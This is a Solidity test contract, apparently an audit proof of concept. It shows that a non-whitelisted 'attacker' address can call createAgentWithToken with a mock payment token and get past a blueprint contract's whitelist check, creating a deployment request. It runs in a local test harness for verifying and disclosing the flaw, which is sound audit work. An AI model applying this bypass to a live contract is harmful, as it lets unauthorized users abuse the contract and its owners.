// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_201_L08_r1 is ExhibitHarness {
    address internal attacker;
    bytes32 internal exploitProjectId;

    function exploit() internal override {
        _impact("token_decimals", 18);

        attacker = vm.addr(0xB0B);
        exploitProjectId = keccak256("l08-token-path-whitelist-bypass");

        _setupPayment();
        _fundAttacker();

        require(!blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            exploitProjectId,
            "base64Proposal",
            address(0),
            "https://example.com",
            address(mockToken)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, , bytes32[] memory deploymentIds) = blueprint.getProjectInfo(exploitProjectId);
        assertGt(deploymentIds.length, 0, "no deployment request created");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
    }

    function _fundAttacker() private {
        mockToken.mint(attacker, 100);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), 100);
    }
}
